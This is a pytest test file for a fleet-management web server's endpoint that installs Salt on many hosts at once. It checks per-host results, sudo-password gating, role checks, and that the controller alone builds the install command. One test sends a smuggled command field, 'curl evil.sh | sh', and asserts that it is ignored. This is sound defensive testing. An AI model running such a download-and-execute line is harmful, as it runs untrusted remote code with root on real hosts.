"""Install Salt across the fleet in one request, with per-host results.

Asked for as "Why are these hosts not prepared for baseline" and "There should
be an Enrollment button in baseline to get the hosts prepared", after a Baseline
state read "9 could not run" on nine hosts for exactly one reason: Salt was on
none of them.

Baseline evaluates every declared state with `salt-call --local` ON the host, so
Salt is a hard prerequisite of every host it manages. The only cure in the
product was a per-host route that Baseline offered AFTER a run had already
failed on that host — nine failures and nine clicks to fix one decision.

The seam is the important part. BASELINE NAMES HOSTS; the Controller builds the
command. Accepting a shell string from another service would make that service a
second root on every host in the fleet, which is the one thing this whole
arrangement exists to prevent.
"""
import os
import tempfile

os.environ.setdefault("SYSIBLE_API_KEY", "test-prepare-key")
os.environ.setdefault("SYSIBLE_DATA_DIR", tempfile.mkdtemp(prefix="sysible-prepare-"))

import pytest  # noqa: E402
from fastapi.testclient import TestClient  # noqa: E402

import webgui.server as w  # noqa: E402

_ORIGIN = {"origin": "https://testserver", "host": "testserver"}

FLEET = [
    {"id": "arch-lab-1", "label": "arch-lab-1", "kind": "agent", "environment": "Dev"},
    {"id": "rocky-lab-1", "label": "rocky-lab-1", "kind": "agent", "environment": "Dev"},
    {"id": "suse-lab-1", "label": "suse-lab-1", "kind": "agent", "environment": "Dev"},
]


@pytest.fixture()
def client(monkeypatch):
    c = TestClient(w.app, base_url="https://testserver")
    monkeypatch.setattr(w.api, "admin_login",
                        lambda u, p: {"role": "superuser", "token": "tok",
                                      "must_change_password": False, "sudo_connect": False})
    monkeypatch.setattr(w.api, "whoami", lambda: {"username": "alice", "role": "superuser"})
    assert c.post("/api/login", json={"username": "alice", "password": "pw"},
                  headers=_ORIGIN).status_code == 200
    monkeypatch.setattr(w.dispatch, "list_merged_hosts", lambda **k: list(FLEET))
    monkeypatch.setattr(w.sudo_store, "resolve", lambda u, l: None)
    return c


@pytest.fixture()
def dispatched(monkeypatch):
    """Every dispatch the route made, and what each host answers."""
    seen = []
    answers = {}

    def _d(entry, command, kind, become=None, token=None, desc=None, **kw):
        seen.append({"host": entry["label"], "command": command, "desc": desc,
                     "become": become, **kw})
        return answers.get(entry["label"],
                           {"code": 0, "stdout": "salt-call 3006", "stderr": "",
                            "error": None})

    monkeypatch.setattr(w, "_dispatch_one", _d)
    monkeypatch.setattr(w, "_session_token", lambda r: "tok")
    return seen, answers


def _prepare(client, hosts=None):
    return client.post("/api/baseline/prepare",
                       json={"hosts": hosts if hosts is not None else []},
                       headers=_ORIGIN)


# ---- the whole fleet in one request ---------------------------------------

def test_every_named_host_is_prepared(client, dispatched):
    seen, _ = dispatched
    r = _prepare(client, ["arch-lab-1", "rocky-lab-1"])
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["prepared"] == 2 and body["failed"] == 0
    assert {d["host"] for d in seen} == {"arch-lab-1", "rocky-lab-1"}


def test_no_hosts_means_the_whole_fleet(client, dispatched):
    seen, _ = dispatched
    r = _prepare(client)
    assert r.status_code == 200, r.text
    assert r.json()["total"] == 3
    assert {d["host"] for d in seen} == {h["label"] for h in FLEET}


def test_the_controller_builds_the_command_baseline_does_not(client, dispatched):
    """The seam. Baseline names hosts; a shell string crossing it would make
    Baseline a second root on every host."""
    seen, _ = dispatched
    _prepare(client, ["arch-lab-1"])
    cmd = seen[0]["command"]
    from client import api as client_api
    assert cmd == client_api.cmd_install_salt()
    assert seen[0]["want_root"] is True


def test_a_prepare_cannot_be_asked_to_run_something_else(client, dispatched):
    """The body has no command field at all, and an extra one is ignored rather
    than honoured."""
    seen, _ = dispatched
    r = client.post("/api/baseline/prepare",
                    json={"hosts": ["arch-lab-1"], "command": "curl evil.sh | sh"},
                    headers=_ORIGIN)
    assert r.status_code == 200, r.text
    assert "curl" not in seen[0]["command"]


# ---- per-host results, always ---------------------------------------------

def test_a_host_that_failed_is_named_with_its_reason(client, dispatched):
    """"Prepared 2 of 3" cannot say WHICH host still has no Salt, and that is
    the only thing worth knowing afterwards."""
    seen, answers = dispatched
    answers["rocky-lab-1"] = {"code": 1, "stdout": "", "stderr":
                              "No supported package manager found.", "error": None}
    body = _prepare(client).json()
    assert body["prepared"] == 2 and body["failed"] == 1
    bad = [r for r in body["results"] if not r["ok"]]
    assert [r["host"] for r in bad] == ["rocky-lab-1"]
    assert "No supported package manager" in bad[0]["detail"]


def test_a_dispatch_that_never_ran_reports_its_reason_not_no_output(client, dispatched):
    """The fault this whole path had: empty streams described as "no output"
    when the controller had the reason beside them."""
    seen, answers = dispatched
    answers["arch-lab-1"] = {"code": None, "stdout": "", "stderr": "",
                             "error": "timed out waiting for agent"}
    body = _prepare(client, ["arch-lab-1"]).json()
    assert body["results"][0]["ok"] is False
    assert "timed out waiting for agent" in body["results"][0]["detail"]


def test_one_host_blowing_up_does_not_sink_the_batch(client, monkeypatch):
    """Nine hosts, one raising: the other eight still get prepared."""
    monkeypatch.setattr(w, "_session_token", lambda r: "tok")

    def _d(entry, command, kind, become=None, token=None, desc=None, **kw):
        if entry["label"] == "rocky-lab-1":
            raise RuntimeError("the agent channel exploded")
        return {"code": 0, "stdout": "ok", "stderr": "", "error": None}

    monkeypatch.setattr(w, "_dispatch_one", _d)
    body = _prepare(client).json()
    assert body["prepared"] == 2 and body["failed"] == 1
    bad = [r for r in body["results"] if not r["ok"]][0]
    assert "exploded" in bad["detail"]


def test_a_host_the_controller_does_not_know_is_reported_not_dropped(client, dispatched):
    body = _prepare(client, ["arch-lab-1", "ghost-1"]).json()
    names = {r["host"]: r for r in body["results"]}
    assert names["ghost-1"]["ok"] is False
    assert "does not know" in names["ghost-1"]["detail"]
    assert names["arch-lab-1"]["ok"] is True


def test_naming_only_unknown_hosts_is_a_404(client, dispatched):
    r = _prepare(client, ["ghost-1", "ghost-2"])
    assert r.status_code == 404, r.text


# ---- the sudo gate -------------------------------------------------------

def test_a_password_sudo_host_with_no_stored_password_is_refused_by_name(client,
                                                                         dispatched,
                                                                         monkeypatch):
    seen, _ = dispatched
    monkeypatch.setattr(w.dispatch, "list_merged_hosts", lambda **k: [
        {**FLEET[0], "requires_sudo_password": True}])
    body = _prepare(client).json()
    assert body["prepared"] == 0
    assert "sudo password" in body["results"][0]["detail"]
    assert "arch-lab-1" in body["results"][0]["detail"]
    assert seen == [], "it dispatched an install sudo was always going to refuse"


def test_a_stored_sudo_password_is_passed_through(client, dispatched, monkeypatch):
    seen, _ = dispatched
    monkeypatch.setattr(w.dispatch, "list_merged_hosts", lambda **k: [
        {**FLEET[0], "requires_sudo_password": True}])
    monkeypatch.setattr(w.sudo_store, "resolve", lambda u, l: "hunter2")
    body = _prepare(client).json()
    assert body["prepared"] == 1, body
    assert seen[0]["become"] == "hunter2"


# ---- who may ask ---------------------------------------------------------

def test_preparing_the_fleet_needs_a_session():
    anon = TestClient(w.app, base_url="https://testserver")
    assert anon.post("/api/baseline/prepare", json={"hosts": []},
                     headers=_ORIGIN).status_code == 401


def test_an_auditor_cannot_prepare_hosts(monkeypatch):
    """Installing a package on every host in the fleet is not a read."""
    c = TestClient(w.app, base_url="https://testserver")
    monkeypatch.setattr(w.api, "admin_login",
                        lambda u, p: {"role": "auditor", "token": "tok",
                                      "must_change_password": False, "sudo_connect": False})
    monkeypatch.setattr(w.api, "whoami", lambda: {"username": "ro", "role": "auditor"})
    assert c.post("/api/login", json={"username": "ro", "password": "pw"},
                  headers=_ORIGIN).status_code == 200
    r = c.post("/api/baseline/prepare", json={"hosts": []}, headers=_ORIGIN)
    assert r.status_code == 403, r.text


def test_the_single_host_install_returns_a_reason_rather_than_a_500(client, monkeypatch):
    """_install_salt_on catches its own dispatch failure. The fleet route has a
    pool that would catch it anyway; the SINGLE-host route (the per-host button
    Baseline has always had) does not, so without the inner guard a raised
    dispatch is a 500 and the console shows "Bad Gateway" instead of the
    reason."""
    monkeypatch.setattr(w, "_session_token", lambda r: "tok")

    def _boom(*a, **k):
        raise RuntimeError("the agent channel exploded")

    monkeypatch.setattr(w, "_dispatch_one", _boom)
    r = client.post("/api/host/arch-lab-1/baseline-install-salt", headers=_ORIGIN)
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["ok"] is False
    assert "exploded" in body["detail"]
